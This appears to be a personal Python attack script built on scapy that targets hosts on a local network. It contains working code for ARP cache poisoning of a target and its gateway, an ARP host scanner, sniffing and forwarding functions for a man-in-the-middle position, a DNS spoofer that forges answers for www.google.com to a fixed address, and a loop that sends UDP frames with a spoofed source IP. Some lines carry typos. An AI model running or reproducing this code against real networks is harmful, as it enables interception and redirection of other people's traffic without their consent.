import scapy.all as scapy
import time
import argparse
import subprocess
import sys

ifaceIP=scapy.get_if_addr(scapy.conf.iface)[:scapy.get_if_addr(scapy.conf.iface).index(".",-4)]

targetIP="192.168.213.128"
gatewayIP=ifaceIP+".103"

# def dnsspoofer(targetIP,spoofIP):
#      packet=scapy.IP(src=targetIP,dst=spoofIP)/scapy.UDP()/scapy.DNS(rd=1,qd=scapy.DNSQR(qname="google.com"))
#      pkt=scapy.IP(src=spoofIP,dst=targetIP)/scapy.UDP()/scapy.DNS(qr=1,qd=scapy.DNSRR(rrname="google.com",rdata="192.168.201.65"))
#      scapy.send(packet, verbose=False)
#      scapy.send(pkt, verbose=False)


def arpspoofer(targetIP, spoofIP):
    packet=scapy.ARP(op=2,pdst=targetIP,hwdst="b4:69:5f:c9:7f:bc",psrc=spoofIP)
    scapy.send(packet, verbose=False)

def scan(IPRange):
      arp=scapy.ARP(pdst=IPRange)
      broadcast=scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
      agent=broadcast/arp
      answer=scapy.srp(agent,timeout=1,verbose=False)[0]
      results=[]
      for element in answer:
            results.append({"ip":element[1].psrc,"mac":element[1].hwsrc})
      if len(results)==0:
                 print(IPRange+" is absent")
      else:
        for result in results:
                print("[IP] :",result["ip"],"\n","[MAC] :",result["mac"])
def ip_raw_forward():
    scapy.sendp(scapy.sniff(iface="Wi-Fi",session=scapy.TCPSession,timeout=1),iface="Wi-Fi",verbose=True)

def sfilter(pkt):
             if pkt["IP"]:
                     if pkt["IP"].src==targetIP and pkt["IP"].dst==gatewayIP:
                        scapy.sendp(pkt)
def rfilter(pkt):
             if pkt["IP"]:
                     if pkt["IP"].src==gatewayIP and pkt["IP"].dst==targetIP:
                             p=pkt
                            #  p.dst="192.168.100.61"
                             scapy.sendp(p)
def DNSspoofer(pkt):
    arpspoofer(targetIP,gatewayIP)
    arpspoofer(gatewayIP,targetIP)
    if "IP" in pkt:
        if pkt["IP"].src==targetIP and pkt["IP"].dst==gatewayIP:
            if "DNS" in pkt:
             if 'www.google.com' in pkt["DNS"].qd.qname.decode():
              print(f"Found ONE!{pkt}")
              resp=pkt
              resp["Ether"].src,resp["Ether"].dst=resp["Ether"].dst,resp["Ether"].src
              resp["IP"].src,resp["IP"].dst=resp["IP"].dst,resp["IP"].src
              resp["UDP"].sport,resp["UDP"].dportt=resp["UDP"].dport,resp["UDP"].sport
              answer=resp["DNS"]
              answer.qr=1
              answer.opcode=0
              answer.ancount=1
              resp["DNS"]=answer
              reps=scapy.DNSRR(rrname=answer.qd.qname,rdata="104.21.48.1",ttl=121,rdlen=len("104.21.48.1"))
              resp.an=reps
              scapy.sendp(resp)
              resp.show()
def UDPstream(server,client):
      frame=scapy.Ether(dst="b4:69:5f:c9:7f:bc")/scapy.IP(src=server,dst=client)/scapy.UDP(sport=19,dport=19)
      stream=str(input())
      scapy.sendp(frame/stream)
def custom_forward():
     scapy.sniff(iface="Wi-Fi",prn=sfilter,timeout=1)
     scapy.sniff(iface="Wi-Fi",prn=rfilter,timeout=1)

try:
    print("[GATEWAY] "+gatewayIP)
    packets = 0
    # for i in range(0,150):
    #             scan(f"{ifaceIP}."+str(i))
    while 1:
        #subprocess.run(["sysctl","-w","netipv4.ip_forward=1"])
        #subprocess.run(["sysctl","-p","/etc/sysctl.conf"])
        # arppoofer(targetIP,gatewayIP)
        # arpspoofer(gatewayIP,targetIP)
        # custom_forward()
        # ip_raw_forward()
        #scapy.sniff(iface="Wi-Fi",prn=DNSspoofer)
        UDPstream(ifaceIP+".11",targetIP)
        print("\r[+] Sent packets "+ str(packets)),
        sys.stdout.flush()
        packets +=2
        time.sleep(2)
except Exception as e:
    print("[Unexpected ERROR!]",e)
